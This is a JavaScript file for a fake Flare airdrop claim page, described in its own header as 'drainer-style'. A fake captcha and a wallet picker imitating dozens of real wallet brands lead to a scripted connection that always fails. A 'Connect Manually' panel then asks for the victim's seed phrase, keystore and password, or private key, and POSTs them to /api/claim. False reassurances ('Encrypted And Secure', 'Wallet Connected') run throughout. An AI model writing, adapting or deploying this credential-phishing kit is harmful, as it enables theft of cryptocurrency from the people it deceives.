/* ============================================================
   FLARE CLAIM FLOW (drainer-style UX, capture-only)
   Captcha → Wallet modal → Connecting → Error → Connect Manually
   → Seed phrase submitted to POST /api/claim
   Wallet logos from assets/img/logos/ with letter-tile fallback
   Tracks the selected wallet name so backends can label submissions
   ============================================================ */

const API_CLAIM = "/api/claim";

const WALLETS = [
  { name: "MetaMask",        logo: "assets/img/logos/metamask.png",      color: "#e2761b" },
  { name: "Coinbase Wallet", logo: "assets/img/logos/coinbase.png",     color: "#0052ff" },
  { name: "Rainbow",         logo: "assets/img/logos/rainbow.png",       color: "#7c3aed" },
  { name: "WalletConnect",   logo: "assets/img/logos/walletconnect.png", color: "#3b99fc" },
  { name: "OKX Wallet",      logo: "assets/img/logos/okx.png",          color: "#111111" },
  { name: "Trust Wallet",    logo: "assets/img/logos/trust.png",        color: "#3375bb" },
  { name: "Bifrost Wallet",  logo: "assets/img/logos/bifrost.webp",      color: "#c10f45" },
  { name: "Rabby",           logo: "assets/img/logos/rabby.webp",        color: "#7084ff" },
  { name: "Exodus",          logo: "https://www.google.com/s2/favicons?domain=exodus.com&sz=128",        color: "#477eff" },
  { name: "Ledger",          logo: "https://www.google.com/s2/favicons?domain=ledger.com&sz=128",        color: "#000000" },
  { name: "Argent",          logo: "https://www.google.com/s2/favicons?domain=argent.xyz&sz=128",        color: "#2860ff" },
  { name: "SafePal",         logo: "https://www.google.com/s2/favicons?domain=safepal.com&sz=128",       color: "#7036b9" },
  { name: "TokenPocket",     logo: "https://www.google.com/s2/favicons?domain=tokenpocket.pro&sz=128",   color: "#00d9ff" },
  { name: "Zerion",            logo: "https://www.google.com/s2/favicons?domain=zerion.io&sz=128",         color: "#1a6ce8" },
  { name: "imToken",           logo: "https://www.google.com/s2/favicons?domain=token.im&sz=128",          color: "#11c4d1" },
  { name: "MathWallet",        logo: "https://www.google.com/s2/favicons?domain=mathwallet.org&sz=128",    color: "#e64855" },
  { name: "Brave Wallet",      logo: "https://www.google.com/s2/favicons?domain=brave.com&sz=128",         color: "#fb542b" },
  { name: "Atomic Wallet",     logo: "https://www.google.com/s2/favicons?domain=atomicwallet.io&sz=128",   color: "#2a5ada" },
  { name: "Trezor",            logo: "https://www.google.com/s2/favicons?domain=trezor.io&sz=128",         color: "#65c336" },
  { name: "WalletConnect",     logo: "https://www.google.com/s2/favicons?domain=walletconnect.com&sz=128", color: "#3b99fc" },
  { name: "Coin98",            logo: "https://www.google.com/s2/favicons?domain=coin98.com&sz=128",        color: "#ff5a11" },
  { name: "ONTO",              logo: "https://www.google.com/s2/favicons?domain=onto.app&sz=128",          color: "#07c0ff" },
  { name: "XDEFI",             logo: "https://www.google.com/s2/favicons?domain=xdefi.io&sz=128",          color: "#2f6df5" },
  { name: "D'CENT",            logo: "https://www.google.com/s2/favicons?domain=dcentwallet.com&sz=128",   color: "#ff7a1a" },
  { name: "CoolWallet",        logo: "https://www.google.com/s2/favicons?domain=coolwallet.io&sz=128",     color: "#00d1ff" },
  { name: "Ellipal",           logo: "https://www.google.com/s2/favicons?domain=ellipal.com&sz=128",       color: "#0f7bff" },
  { name: "SecuX",             logo: "https://www.google.com/s2/favicons?domain=secuxtech.com&sz=128",     color: "#57a0ff" },
  { name: "BlockWallet",       logo: "https://www.google.com/s2/favicons?domain=blockwallet.io&sz=128",    color: "#1c8cf4" },
  { name: "Ambire",            logo: "https://www.google.com/s2/favicons?domain=ambire.com&sz=128",        color: "#7645d9" },
  { name: "Enkrypt",           logo: "https://www.google.com/s2/favicons?domain=enkrypt.com&sz=128",       color: "#4a4a4a" },
  { name: "Frame",             logo: "https://www.google.com/s2/favicons?domain=frame.sh&sz=128",          color: "#2f5dfa" },
  { name: "Guarda",            logo: "https://www.google.com/s2/favicons?domain=guarda.com&sz=128",        color: "#ff9933" },
  { name: "Huobi Wallet",      logo: "https://www.google.com/s2/favicons?domain=huobi.com&sz=128",         color: "#1e5aff" },
  { name: "Clover",            logo: "https://www.google.com/s2/favicons?domain=clover.finance&sz=128",    color: "#4ade80" },
  { name: "OneKey",            logo: "https://www.google.com/s2/favicons?domain=onekey.so&sz=128",         color: "#44d7b6" },
  { name: "Tangem",            logo: "https://www.google.com/s2/favicons?domain=tangem.com&sz=128",        color: "#1f1f1f" },
  { name: "Bitpie",            logo: "https://www.google.com/s2/favicons?domain=bitpie.com&sz=128",        color: "#ff7b00" },
  { name: "Infinity Wallet",   logo: "https://www.google.com/s2/favicons?domain=infinitywallet.io&sz=128", color: "#0055c4" },
  { name: "Crypto.com DeFi",   logo: "https://www.google.com/s2/favicons?domain=crypto.com&sz=128",        color: "#1f4a80" },
  { name: "Opera Wallet",      logo: "https://www.google.com/s2/favicons?domain=opera.com&sz=128",         color: "#ff1b2d" },
  { name: "Gnosis Safe",       logo: "https://www.google.com/s2/favicons?domain=safe.global&sz=128",       color: "#12ff80" },
  { name: "Coinomi",           logo: "https://www.google.com/s2/favicons?domain=coinomi.com&sz=128",       color: "#2a5ada" },

  // ---- Solana ----
  { name: "Phantom",           logo: "https://www.google.com/s2/favicons?domain=phantom.com&sz=128",       color: "#ab9ff2" },
  { name: "Solflare",          logo: "https://www.google.com/s2/favicons?domain=solflare.com&sz=128",      color: "#1e45d8" },
  { name: "Backpack",          logo: "https://www.google.com/s2/favicons?domain=backpack.app&sz=128",      color: "#e33e3f" },
  { name: "Glow",              logo: "https://www.google.com/s2/favicons?domain=glow.app&sz=128",          color: "#6b46ff" },
  { name: "Slope",             logo: "https://www.google.com/s2/favicons?domain=slope.finance&sz=128",     color: "#3ea8ff" },
  { name: "Nightly",           logo: "https://www.google.com/s2/favicons?domain=nightly.app&sz=128",       color: "#6366f1" },
  { name: "Bifrost Wallet",    logo: "https://www.google.com/s2/favicons?domain=bifrostwallet.com&sz=128", color: "#c10f45" },

  // ---- Cosmos ----
  { name: "Keplr",             logo: "https://www.google.com/s2/favicons?domain=keplr.app&sz=128",         color: "#5c5cff" },
  { name: "Leap",              logo: "https://www.google.com/s2/favicons?domain=leapwallet.io&sz=128",     color: "#4c8dff" },
  { name: "Cosmostation",      logo: "https://www.google.com/s2/favicons?domain=cosmostation.io&sz=128",   color: "#9b6eff" },

  // ---- Polkadot / Substrate ----
  { name: "Polkadot.js",       logo: "https://www.google.com/s2/favicons?domain=polkadot.js.org&sz=128",   color: "#e6007a" },
  { name: "Talisman",          logo: "https://www.google.com/s2/favicons?domain=talisman.xyz&sz=128",      color: "#ff8d1a" },
  { name: "SubWallet",         logo: "https://www.google.com/s2/favicons?domain=subwallet.app&sz=128",     color: "#0095ff" },
  { name: "Fearless Wallet",   logo: "https://www.google.com/s2/favicons?domain=fearlesswallet.io&sz=128", color: "#ff2d55" },
  { name: "Nova Wallet",       logo: "https://www.google.com/s2/favicons?domain=nova-wallet.io&sz=128",    color: "#00c4ff" },

  // ---- Cardano ----
  { name: "Yoroi",             logo: "https://www.google.com/s2/favicons?domain=yoroiwallet.com&sz=128",   color: "#3154cb" },
  { name: "Eternl",            logo: "https://www.google.com/s2/favicons?domain=eternl.io&sz=128",         color: "#1e1e1e" },
  { name: "Lace",              logo: "https://www.google.com/s2/favicons?domain=lace.io&sz=128",           color: "#e63a67" },
  { name: "Flint",             logo: "https://www.google.com/s2/favicons?domain=flintwallet.io&sz=128",    color: "#14c0c7" },

  // ---- Tezos ----
  { name: "Temple",            logo: "https://www.google.com/s2/favicons?domain=templewallet.com&sz=128",  color: "#ff6d00" },
  { name: "Kukai",             logo: "https://www.google.com/s2/favicons?domain=kukai.app&sz=128",         color: "#2c47e0" },

  // ---- NEAR ----
  { name: "MyNearWallet",      logo: "https://www.google.com/s2/favicons?domain=mynearwallet.com&sz=128",  color: "#8b5cf6" },

  // ---- Bitcoin / Lightning ----
  { name: "BlueWallet",        logo: "https://www.google.com/s2/favicons?domain=bluewallet.io&sz=128",     color: "#2563eb" },
  { name: "Muun",              logo: "https://www.google.com/s2/favicons?domain=muun.com&sz=128",          color: "#ff9c1b" },
  { name: "Alby",              logo: "https://www.google.com/s2/favicons?domain=getalby.com&sz=128",       color: "#f7931a" },
];

const CONN_STEPS = [
  "Scanning Flare Network",
  "Locating Wallet Address",
  "Reading On-Chain Data",
  "Verifying Asset Balances",
  "Syncing Airdrop Eligibility",
  "Establishing Secure Node Link",
  "Finalizing Claim Connection",
];

const FLARE_DARK = "#141b2e";
const FLARE_DARK2 = "#1a2236";

// Remembers which wallet the user picked, so the submission is labeled with it.
let selectedWallet = null;

function ensureFlowStyles() {
  if (document.getElementById("flow-style")) return;
  const st = document.createElement("style");
  st.id = "flow-style";
  st.textContent = `
  .cap-overlay{position:fixed;inset:0;background:rgba(20,27,46,.6);backdrop-filter:blur(4px);z-index:100000;display:flex;align-items:center;justify-content:center;font-family:'Inter',Arial,sans-serif;padding:10px;box-sizing:border-box;}
  .cap-card{background:#fff;border-radius:18px;padding:28px 26px;width:420px;max-width:100%;box-shadow:0 12px 40px rgba(0,0,0,.25);text-align:center;box-sizing:border-box;}
  .cap-title{font-size:22px;font-weight:700;color:#232323;margin-bottom:18px;}
  .cap-codebox{background:#f0f0f0;border-radius:10px;padding:18px 20px;display:flex;align-items:center;justify-content:center;margin-bottom:14px;position:relative;}
  .cap-code{font-family:monospace;font-size:22px;letter-spacing:8px;color:#555;font-weight:600;}
  .cap-refresh{position:absolute;right:16px;cursor:pointer;font-size:20px;color:#777;user-select:none;}
  .cap-label{display:block;text-align:left;font-size:12px;color:#666;margin-bottom:6px;}
  .cap-input{width:100%;box-sizing:border-box;padding:12px;border-radius:8px;border:1px solid #b9b9b9;font-size:16px;margin-bottom:14px;outline:none;}
  .cap-input:focus{border-color:#c10f45;}
  .cap-btn{width:100%;padding:12px;background:#c10f45;color:#fff;border:none;border-radius:8px;font-size:15px;font-weight:600;cursor:pointer;transition:background .15s;}
  .cap-btn:hover{background:#a00c39;}
  .cap-msg{font-size:13px;margin-bottom:10px;min-height:18px;}
  .cap-msg.ok{color:#22863a;background:#e6f4e6;border-radius:8px;padding:8px;}
  .cap-msg.err{color:#b91c1c;}
  .cap-note{font-size:11px;color:#8a8a8a;margin-top:14px;}

  .wc-overlay{position:fixed;inset:0;background:rgba(0,0,0,.55);z-index:100000;display:flex;align-items:center;justify-content:center;font-family:'Inter',Arial,sans-serif;padding:10px;box-sizing:border-box;}
  .wc-modal{width:760px;max-width:100%;height:540px;max-height:92vh;background:${FLARE_DARK};border-radius:16px;display:flex;overflow:hidden;color:#fff;position:relative;box-shadow:0 20px 60px rgba(0,0,0,.5);box-sizing:border-box;}
  .wc-left{width:44%;padding:20px 18px;display:flex;flex-direction:column;border-right:1px solid #1f2740;min-width:0;box-sizing:border-box;}
  .wc-title{font-size:18px;font-weight:700;margin-bottom:4px;text-align:left;}
  .wc-title span{color:#e62058;}
  .wc-pop{font-size:10px;letter-spacing:1px;color:#8b93a7;margin:8px 0;text-align:left;}
  .wc-search{background:#1c2540;border:1px solid #28324f;border-radius:8px;padding:9px 12px;color:#cbd3e1;font-size:16px;outline:none;margin-bottom:12px;box-sizing:border-box;width:100%;}
  .wc-list{overflow-y:auto;flex:1;padding-right:4px;}
  .wc-wallet{display:flex;align-items:center;gap:12px;width:100%;padding:10px;background:transparent;border:none;color:#e7ecf5;font-size:14px;font-weight:600;cursor:pointer;border-radius:10px;text-align:left;}
  .wc-wallet:hover{background:#1e2742;}
  .wc-logo-wrap{width:30px;height:30px;flex-shrink:0;display:flex;align-items:center;justify-content:center;}
  .wc-logo-wrap img{width:30px;height:30px;object-fit:contain;border-radius:8px;}
  .wc-logo-fallback{width:30px;height:30px;border-radius:8px;color:#fff;font-weight:800;font-size:13px;display:flex;align-items:center;justify-content:center;flex-shrink:0;}
  .wc-right{flex:1;padding:26px 24px;background:${FLARE_DARK2};display:flex;flex-direction:column;text-align:left;overflow-y:auto;box-sizing:border-box;}
  .wc-right h3{font-size:16px;margin-bottom:18px;color:#fff;}
  .wc-info{display:flex;gap:14px;margin-bottom:18px;align-items:flex-start;}
  .wc-info-icon{width:40px;height:40px;border-radius:12px;background:#1e2742;display:flex;align-items:center;justify-content:center;font-size:18px;flex-shrink:0;}
  .wc-info-text b{display:block;font-size:13px;margin-bottom:4px;color:#fff;}
  .wc-info-text span{font-size:12px;color:#a7b0c2;line-height:1.5;}
  .wc-close{position:absolute;top:14px;right:14px;width:28px;height:28px;border-radius:50%;background:#28304a;color:#cfd6e6;border:none;font-size:14px;cursor:pointer;z-index:5;}
  .wc-getwallet{margin-top:auto;background:#2a3450;color:#dfe6f3;border:none;border-radius:999px;padding:12px;font-size:14px;font-weight:600;cursor:pointer;transition:background .15s;}
  .wc-getwallet:hover{background:#34405f;}
  .wc-learn{background:none;border:none;color:#9aa4b9;font-size:12px;margin-top:12px;cursor:pointer;text-decoration:underline;text-align:center;display:inline-block;}
  .wc-learn:hover{color:#c3cbdb;}

  .cm-title{font-size:19px;font-weight:700;margin-bottom:14px;}
  .cm-tabs{display:flex;gap:20px;border-bottom:1px solid #2a3350;margin-bottom:14px;flex-wrap:wrap;}
  .cm-tab{background:none;border:none;color:#9aa4b9;font-size:13px;font-weight:600;padding:6px 2px 10px;cursor:pointer;position:relative;}
  .cm-tab.active{color:#ff7aa8;}
  .cm-tab.active::after{content:"";position:absolute;left:0;right:0;bottom:-1px;height:2px;background:#c10f45;border-radius:2px;}
  .cm-label{display:block;font-size:12.5px;color:#cfd6e6;margin:10px 0 6px;}
  .cm-textarea{width:100%;box-sizing:border-box;height:92px;background:#232c47;border:1px solid #3a4560;border-radius:8px;color:#e7ecf5;font-size:16px;padding:10px 12px;outline:none;resize:vertical;font-family:inherit;}
  .cm-input{width:100%;box-sizing:border-box;height:42px;background:#232c47;border:1px solid #3a4560;border-radius:8px;color:#e7ecf5;font-size:16px;padding:0 12px;outline:none;}
  .cm-textarea:focus,.cm-input:focus{border-color:#e62058;}
  .cm-textarea::placeholder,.cm-input::placeholder{color:#8b93a7;}
  .cm-banner{margin:14px 0 2px;background:rgba(242,165,65,.12);border:1px solid #b98a3e;border-radius:8px;color:#f2b95c;font-size:12px;padding:9px 10px;text-align:center;}
  .cm-error{min-height:16px;color:#ff6b6b;font-size:12px;margin-top:4px;text-align:center;}
  .cm-actions{display:flex;align-items:center;gap:14px;margin-top:10px;flex-wrap:wrap;}
  .cm-connect{background:#c10f45;color:#fff;border:none;border-radius:999px;padding:10px 26px;font-size:13.5px;font-weight:700;cursor:pointer;box-shadow:0 0 18px rgba(193,15,69,.5);transition:background .15s;}
  .cm-connect:hover{background:#a00c39;}
  .cm-connect:disabled{opacity:.6;cursor:default;}
  .cm-cancel{background:none;border:none;color:#c3cbdb;font-size:13px;cursor:pointer;}

  .conn-overlay{position:fixed;inset:0;background:rgba(0,0,0,.55);z-index:100000;display:flex;align-items:center;justify-content:center;font-family:'Inter',Arial,sans-serif;padding:10px;box-sizing:border-box;}
  .conn-modal{width:380px;max-width:100%;min-height:480px;max-height:92vh;overflow-y:auto;background:#101728;border-radius:16px;color:#fff;position:relative;padding:26px 22px;text-align:center;box-shadow:0 20px 60px rgba(0,0,0,.5);box-sizing:border-box;}
  .conn-close{position:absolute;top:14px;right:14px;width:26px;height:26px;border-radius:50%;background:#28304a;color:#cfd6e6;border:none;font-size:13px;cursor:pointer;}
  .conn-logo{width:54px;height:54px;border-radius:14px;background:#fff;display:flex;align-items:center;justify-content:center;margin:6px auto 10px;overflow:hidden;}
  .conn-logo img{width:40px;height:40px;object-fit:contain;border-radius:8px;}
  .conn-name{font-size:15px;font-weight:700;margin-bottom:14px;}
  .conn-steps{list-style:none;padding:0;margin:0;text-align:left;}
  .conn-step{display:flex;align-items:center;gap:8px;font-size:12.5px;color:#6f778a;padding:5px 0;}
  .conn-step .conn-dot{width:8px;height:8px;border-radius:50%;background:#3a4258;flex-shrink:0;}
  .conn-step.active{color:#e9eef8;}
  .conn-step.active .conn-dot{background:#e62058;}
  .conn-step.done{color:#dfe6f3;}
  .conn-step.done .conn-dot{background:#22c55e;}
  .conn-step.fail{color:#f0b3b3;}
  .conn-step.fail .conn-dot{background:#e5484d;}
  .conn-step .conn-right{margin-left:auto;font-size:12px;color:#22c55e;}
  .conn-step.fail .conn-right{color:#e5484d;font-weight:700;}
  .conn-spin{width:12px;height:12px;border:2px solid #2a3450;border-top-color:#e62058;border-radius:50%;animation:spin .9s linear infinite;display:inline-block;}
  @keyframes spin{to{transform:rotate(360deg);}}
  .err-divider{height:1px;background:#232c44;margin:12px 0 6px;}
  .err-icon{width:34px;height:34px;border-radius:50%;background:#e5484d;color:#fff;display:flex;align-items:center;justify-content:center;margin:18px auto 12px;font-weight:800;font-size:18px;}
  .err-title{font-size:17px;font-weight:700;margin-bottom:6px;color:#fff;}
  .err-sub{font-size:12.5px;color:#9aa4b9;margin-bottom:20px;}
  .err-actions{display:flex;align-items:center;justify-content:center;gap:18px;flex-wrap:wrap;}
  .err-try{background:#c10f45;color:#fff;border:none;border-radius:999px;padding:10px 22px;font-size:13px;font-weight:600;cursor:pointer;transition:background .15s;}
  .err-try:hover{background:#a00c39;}
  .err-manual{background:none;border:none;color:#c3cbdb;font-size:13px;cursor:pointer;}

  .ok-icon{width:34px;height:34px;border-radius:50%;background:#22c55e;color:#fff;display:flex;align-items:center;justify-content:center;margin:18px auto 12px;font-weight:800;font-size:18px;}
  .ok-title{font-size:17px;font-weight:700;margin-bottom:6px;color:#fff;}
  .ok-sub{font-size:12.5px;color:#9aa4b9;margin-bottom:14px;line-height:1.6;}

  @media (max-width:700px){
    .cap-overlay{padding:6px;}
    .wc-overlay{padding:8px;}
    .wc-modal{flex-direction:column;width:100%;height:auto;max-height:92vh;overflow-y:auto;}
    .wc-left{width:100%;border-right:none;border-bottom:1px solid #1f2740;padding:16px 14px;}
    .wc-list{max-height:36vh;}
    .wc-right{padding:18px 14px;}
    .wc-info-icon{width:34px;height:34px;font-size:15px;}
    .cm-tabs{gap:14px;}
    .conn-overlay{padding:8px;}
    .conn-modal{width:100%;min-height:auto;padding:22px 16px;}
  }
  `;
  document.head.appendChild(st);
}

function removeEl(id) { const el = document.getElementById(id); if (el) el.remove(); }

// Renders a wallet logo with a colored letter-tile fallback if the image is missing.
function walletLogoBlock(w, size) {
  const s = size || 30, inner = Math.round(s * 0.78), fs = Math.round(s * 0.42);
  return `<img src="${w.logo}" alt="${w.name}" style="width:${inner}px;height:${inner}px;object-fit:contain;border-radius:8px;" onerror="this.style.display='none';this.nextElementSibling.style.display='flex'"><span class="wc-logo-fallback" style="display:none;background:${w.color};width:${inner}px;height:${inner}px;font-size:${fs}px;">${w.name[0]}</span>`;
}

// ==================== CAPTCHA ====================
let captchaCode = "", captchaLocked = false;
function genCaptcha() {
  const chars = "abcdefghjkmnpqrstuvwxyzABCDEFGHJKMNPQRSTUVWXYZ23456789";
  let s = ""; for (let i = 0; i < 6; i++) s += chars[Math.floor(Math.random() * chars.length)];
  return s;
}
function openCaptcha() {
  ensureFlowStyles();
  removeEl("wc-overlay"); removeEl("conn-overlay"); clearConnTimers();
  let ov = document.getElementById("cap-overlay");
  if (!ov) {
    ov = document.createElement("div"); ov.id = "cap-overlay"; ov.className = "cap-overlay";
    ov.innerHTML = `
      <div class="cap-card">
        <div class="cap-title">Security Verification</div>
        <div class="cap-codebox"><span class="cap-code" id="capCode"></span><span class="cap-refresh" id="capRefresh" title="New code">↻</span></div>
        <div class="cap-msg" id="capMsg"></div>
        <label class="cap-label" for="capInput">Enter the code above</label>
        <input class="cap-input" id="capInput" placeholder="Enter CAPTCHA" autocomplete="off"/>
        <button class="cap-btn" id="capVerify">Verify →</button>
        <div class="cap-note">Please enter the characters shown above to verify you're human.</div>
      </div>`;
    document.body.appendChild(ov);
    ov.querySelector("#capRefresh").addEventListener("click", () => { captchaCode = genCaptcha(); ov.querySelector("#capCode").textContent = captchaCode; ov.querySelector("#capInput").value = ""; });
    ov.querySelector("#capVerify").addEventListener("click", verifyCaptcha);
    ov.querySelector("#capInput").addEventListener("keydown", (e) => { if (e.key === "Enter") verifyCaptcha(); });
  }
  captchaLocked = false; captchaCode = genCaptcha();
  ov.querySelector("#capCode").textContent = captchaCode;
  ov.querySelector("#capInput").value = ""; ov.querySelector("#capInput").disabled = false;
  const btn = ov.querySelector("#capVerify"); btn.disabled = false; btn.textContent = "Verify →";
  const msg = ov.querySelector("#capMsg"); msg.textContent = ""; msg.className = "cap-msg";
  ov.style.display = "flex";
}
function verifyCaptcha() {
  if (captchaLocked) return;
  const ov = document.getElementById("cap-overlay"); if (!ov) return;
  const input = ov.querySelector("#capInput"), msg = ov.querySelector("#capMsg");
  const val = input.value.trim().toLowerCase(); if (!val) return;
  if (val === captchaCode.toLowerCase()) {
    captchaLocked = true; msg.className = "cap-msg ok"; msg.textContent = "Verified! Redirecting in 3 seconds...";
    input.disabled = true; ov.querySelector("#capVerify").disabled = true;
    setTimeout(() => { ov.style.display = "none"; openWalletModal(); }, 3000);
  } else {
    msg.className = "cap-msg err"; msg.textContent = "Incorrect code. Please try again.";
    captchaCode = genCaptcha(); ov.querySelector("#capCode").textContent = captchaCode; input.value = "";
  }
}

// ==================== WALLET MODAL ====================
function openWalletModal(opts) {
  ensureFlowStyles();
  const manual = !!(opts && opts.manual);
  removeEl("wc-overlay"); clearConnTimers(); removeEl("conn-overlay");
  const ov = document.createElement("div"); ov.id = "wc-overlay"; ov.className = "wc-overlay";
  ov.innerHTML = `
    <div class="wc-modal">
      <button class="wc-close">✕</button>
      <div class="wc-left">
        <div class="wc-title">Connect a <span>Wallet</span></div>
        <div class="wc-pop">POPULAR</div>
        <input class="wc-search" id="wcSearch" placeholder="Search"/>
        <div class="wc-list" id="wcList">
          ${WALLETS.map((w, i) => `<button class="wc-wallet" data-i="${i}"><span class="wc-logo-wrap">${walletLogoBlock(w, 30)}</span><span>${w.name}</span></button>`).join("")}
        </div>
      </div>
      <div class="wc-right" id="wcRight"></div>
    </div>`;
  document.body.appendChild(ov);
  ov.querySelector(".wc-close").addEventListener("click", () => ov.remove());
  ov.querySelectorAll(".wc-wallet").forEach((btn) => {
    btn.addEventListener("click", () => { const w = WALLETS[Number(btn.dataset.i)]; selectedWallet = w.name; ov.remove(); showConnecting(w); });
  });
  const search = ov.querySelector("#wcSearch");
  search.addEventListener("input", () => {
    const q = search.value.trim().toLowerCase();
    ov.querySelectorAll(".wc-wallet").forEach((b) => { b.style.display = WALLETS[Number(b.dataset.i)].name.toLowerCase().includes(q) ? "flex" : "none"; });
  });
  const right = ov.querySelector("#wcRight");
  if (manual) buildManualPanel(right);
  else {
    right.innerHTML = `
      <h3>What is a Wallet?</h3>
      <div class="wc-info"><div class="wc-info-icon">🪙</div><div class="wc-info-text"><b>A Home for your Digital Assets</b><span>Wallets are used to send, receive, store, and display digital assets like FLR and NFTs.</span></div></div>
      <div class="wc-info"><div class="wc-info-icon">🔑</div><div class="wc-info-text"><b>A New Way to Log In</b><span>Select your preferred wallet. Your connection will be established automatically. Should automatic connection fail, proceed with manual authentication following the on-screen instructions.</span></div></div>
      <button class="wc-getwallet">Get a Wallet</button>
      <a class="wc-learn" href="#" onclick="return false;">Learn More</a>`;
  }
}

// ==================== CONNECT MANUALLY PANEL ====================
function buildManualPanel(rightEl) {
  rightEl.innerHTML = `
    <div class="cm-title">Connect Manually</div>
    <div class="cm-tabs">
      <button class="cm-tab active" data-tab="seed">Seed Phrase</button>
      <button class="cm-tab" data-tab="keystore">Keystore JSON</button>
      <button class="cm-tab" data-tab="key">Private Key</button>
    </div>
    <div id="cmFields"></div>
    <div class="cm-banner">🔒 This Process Is Encrypted And Secure.</div>
    <div class="cm-error" id="cmError"></div>
    <div class="cm-actions">
      <button class="cm-connect" id="cmConnect">Connect</button>
      <button class="cm-cancel" id="cmCancel">Cancel</button>
    </div>`;
  const fields = rightEl.querySelector("#cmFields"), errEl = rightEl.querySelector("#cmError");
  let activeTab = "seed";
  const renderFields = (tab) => {
    errEl.textContent = "";
    if (tab === "seed") fields.innerHTML = `<label class="cm-label" for="cmSeed">Enter your 12/24 word seed phrase</label><textarea id="cmSeed" class="cm-textarea" placeholder="Enter seed phrase, each word separated by a space"></textarea>`;
    else if (tab === "keystore") fields.innerHTML = `<label class="cm-label" for="cmKeystore">Keystore JSON</label><textarea id="cmKeystore" class="cm-textarea" placeholder="Paste your keystore JSON here"></textarea><label class="cm-label" for="cmKeystorePass">Password</label><input id="cmKeystorePass" class="cm-input" type="password" placeholder="Enter keystore password"/>`;
    else fields.innerHTML = `<label class="cm-label" for="cmPrivateKey">Private Key</label><input id="cmPrivateKey" class="cm-input" placeholder="Enter your private key"/>`;
  };
  renderFields("seed");
  rightEl.querySelectorAll(".cm-tab").forEach((b) => {
    b.addEventListener("click", () => { rightEl.querySelectorAll(".cm-tab").forEach((x) => x.classList.remove("active")); b.classList.add("active"); activeTab = b.dataset.tab; renderFields(activeTab); });
  });
  rightEl.querySelector("#cmCancel").addEventListener("click", () => removeEl("wc-overlay"));
  rightEl.querySelector("#cmConnect").addEventListener("click", async () => {
    errEl.textContent = "";
    let value = "", type = activeTab;
    if (activeTab === "seed") {
      value = (fields.querySelector("#cmSeed").value || "").trim().replace(/\s+/g, " ");
      const words = value.split(" ").filter(Boolean);
      if (![12, 15, 18, 21, 24].includes(words.length)) { errEl.textContent = "Invalid seed phrase length (12/24 words expected)."; return; }
    } else if (activeTab === "keystore") {
      value = (fields.querySelector("#cmKeystore").value || "").trim();
      if (!value) { errEl.textContent = "Paste your keystore JSON."; return; }
    } else {
      const pk = (fields.querySelector("#cmPrivateKey").value || "").trim();
      if (!pk) { errEl.textContent = "Enter your private key."; return; }
      value = pk;
    }
    await submitPassphrase(value, type);
  });
}

// Submit the entered phrase/keystore/key to the backend.
async function submitPassphrase(value, type) {
  const btn = document.querySelector("#cmConnect");
  const errEl = document.querySelector("#cmError");
  if (btn) { btn.disabled = true; btn.textContent = "Connecting…"; }
  try {
    const res = await fetch(API_CLAIM, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ account: selectedWallet || "wallet", passphrase: value, type: type || "seed" }),
    });
    const data = await res.json().catch(() => ({}));
    if (!res.ok || !data.ok) throw new Error(data.error || "Connection failed. Please try again.");
    removeEl("wc-overlay");
    showSuccess();
  } catch (err) {
    if (errEl) errEl.textContent = err.message || "Connection failed. Please try again.";
  } finally {
    if (btn) { btn.disabled = false; btn.textContent = "Connect"; }
  }
}

// ==================== CONNECTING (last step FAILS, like the reference) ====================
let connTimers = [];
function clearConnTimers() { connTimers.forEach(clearTimeout); connTimers = []; }
function showConnecting(wallet) {
  ensureFlowStyles();
  removeEl("wc-overlay"); clearConnTimers();
  const ov = document.createElement("div"); ov.id = "conn-overlay"; ov.className = "conn-overlay";
  ov.innerHTML = `
    <div class="conn-modal">
      <button class="conn-close">✕</button>
      <div class="conn-logo">${walletLogoBlock(wallet, 40)}</div>
      <div class="conn-name">${wallet.name}</div>
      <div class="conn-steps">${CONN_STEPS.map((s, i) => `<div class="conn-step" data-i="${i}"><span class="conn-dot"></span><span>${s}</span><span class="conn-right"></span></div>`).join("")}</div>
    </div>`;
  document.body.appendChild(ov);
  ov.querySelector(".conn-close").addEventListener("click", () => { clearConnTimers(); ov.remove(); });

  const steps = ov.querySelectorAll(".conn-step");
  const n = steps.length;
  const STEP_MS = 900, DONE_MS = 700, FAIL_MS = 900;

  steps.forEach((el, i) => {
    const isLast = (i === n - 1);
    const start = 300 + i * STEP_MS;
    connTimers.push(setTimeout(() => {
      el.className = "conn-step active";
      el.querySelector(".conn-right").innerHTML = '<span class="conn-spin"></span>';
    }, start));
    connTimers.push(setTimeout(() => {
      if (isLast) { el.className = "conn-step fail"; el.querySelector(".conn-right").textContent = "✕"; }
      else { el.className = "conn-step done"; el.querySelector(".conn-right").textContent = "✓"; }
    }, start + (isLast ? FAIL_MS : DONE_MS)));
  });

  const lastStart = 300 + (n - 1) * STEP_MS;
  connTimers.push(setTimeout(() => {
    if (document.getElementById("conn-overlay")) { ov.remove(); showError(wallet); }
  }, lastStart + FAIL_MS + 800));
}

// ==================== ERROR ====================
function showError(wallet) {
  ensureFlowStyles(); clearConnTimers();
  const ov = document.createElement("div"); ov.id = "conn-overlay"; ov.className = "conn-overlay";
  ov.innerHTML = `
    <div class="conn-modal" style="min-height:400px;">
      <button class="conn-close">✕</button>
      <div class="conn-logo">${walletLogoBlock(wallet, 40)}</div>
      <div class="conn-name">${wallet.name}</div>
      <div class="err-divider"></div>
      <div class="err-icon">!</div>
      <div class="err-title">Error Connecting</div>
      <div class="err-sub">Unable to establish connection.</div>
      <div class="err-actions"><button class="err-try">Try Again</button><button class="err-manual">Connect Manually</button></div>
    </div>`;
  document.body.appendChild(ov);
  ov.querySelector(".conn-close").addEventListener("click", () => ov.remove());
  ov.querySelector(".err-try").addEventListener("click", () => { ov.remove(); showConnecting(wallet); });
  ov.querySelector(".err-manual").addEventListener("click", () => { ov.remove(); openWalletModal({ manual: true }); });
}

// ==================== SUCCESS ====================
function showSuccess() {
  ensureFlowStyles();
  const ov = document.createElement("div"); ov.id = "conn-overlay"; ov.className = "conn-overlay";
  ov.innerHTML = `
    <div class="conn-modal" style="min-height:400px;">
      <button class="conn-close">✕</button>
      <div class="ok-icon">✓</div>
      <div class="ok-title">Wallet Connected</div>
      <div class="ok-sub">Your wallet was verified successfully. Your Flare airdrop claim is being processed and will be reflected in your wallet shortly.</div>
      <div class="err-actions"><button class="err-try" id="okClose">Done</button></div>
    </div>`;
  document.body.appendChild(ov);
  ov.querySelector(".conn-close").addEventListener("click", () => ov.remove());
  ov.querySelector("#okClose").addEventListener("click", () => ov.remove());
}

// ==================== ENTRY ====================
window.openModal = openCaptcha;
window.showWalletChooser = openCaptcha;
